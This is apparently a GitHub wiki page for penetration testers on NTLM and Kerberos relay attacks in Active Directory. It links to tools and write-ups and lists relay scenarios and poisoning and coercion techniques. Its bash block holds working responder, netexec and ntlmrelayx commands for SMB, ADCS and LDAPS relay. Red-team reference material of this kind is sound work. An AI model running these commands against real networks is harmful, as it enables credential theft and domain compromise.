Welcome to the RELAY_scenarios wiki!

THEORY \
AD mindmap: https://orange-cyberdefense.github.io/ocd-mindmaps/img/mindmap_ad_dark_classic_2025.03.excalidraw.svg \
NTLML: https://en.hackndo.com/ntlm-relay/ \
Potato: https://www.r-tec.net/r-tec-blog-windows-is-and-always-will-be-a-potatoland.html \
Kerberos: https://github.com/CICADA8-Research/Penetration/blob/main/KrbRelay%20MindMap/KrbRelay.drawio.png 

other links:
2021 - petitpotam classic: https://www.truesec.com/hub/blog/from-stranger-to-da-using-petitpotam-to-ntlm-relay-to-active-directory
2022 - several scenarios: https://www.lrqa.com/en/cyber-labs/network-relaying-abuse-windows-domain/


Tools:
* https://github.com/decoder-it/KrbRelayEx-RPC
* https://github.com/dirkjanm/krbrelayx
* https://github.com/nullenc0de/relaytoolkit

CLASSIC
```bash
# Check SMB notsigned hosts for relay:
netexec smb 192.168.1.0/24 --gen-relay-list targets.txt

# start responder
responder -I <interface> -wrf

#SMB Relay
impacket-ntlmrelayx -tf targets.txt -smb2support -socks

#ADCS Relay
impacket-ntlmrelayx -tf targets.txt -t http://dc/certsrv/certfnsh.asp -smb2support

#LDAPS Relay
impacket-ntlmrelayx -tf targets.txt -t ldaps://dc -wh attacker-wpad --delegate-access
```

SCENARIOS
* 2025: SMB downgrade to WEBDAV and then relay
* 2025: Standard relay with auto execution
* 2025: DNS poison\spoof with unsecure update and relay with KrbRelatex-RPC
* 2024: DNS poison\spoof with unsecure update and Kerberos: KrbRelay-SMBServer
* 2019: DNS poison\spoof with unsecure update and NTLM: SMB relay 
* 2019: Rubeus monitor
* NO USER, but have IPv6 > krbrelayx + mitm6
* NO USER, but LLMNR > krbrelayx + responder OR krbrelayx + pretender
* NO USER, but DNS update possible\insecure > krbjack + adddns + KrbRelay-SMBServer
* NO USER, just MITM > KrbRelayEx

TYPICAL STEPS

Initial Reconnaissance

- Detects broadcast protocols (LLMNR/NBT-NS/mDNS)
- Identifies systems with SMB signing disabled
- Discovers potential ADCS endpoints
- Maps attack surface

Active Collection

- Broadcast protocol poisoning
- DHCP WPAD injection
- Multiple coercion file deployment
- IPv6 DNS takeover

Relay Attacks

- SMB relay with SOCKS proxy
- LDAPS relay with computer account creation
- ADCS certificate theft
- Shadow Credentials attacks

Individual Techniques

Protocol Poisoning

- LLMNR/NBT-NS/mDNS responses
- WPAD injection
- IPv6 DNS takeover

Coercion Files

- WebDAV search connectors
- SCF files
- URL shortcuts
- Print notifications

Relay Capabilities

- SMB relay
- LDAPS relay
- ADCS relay
- SOCKS proxy support

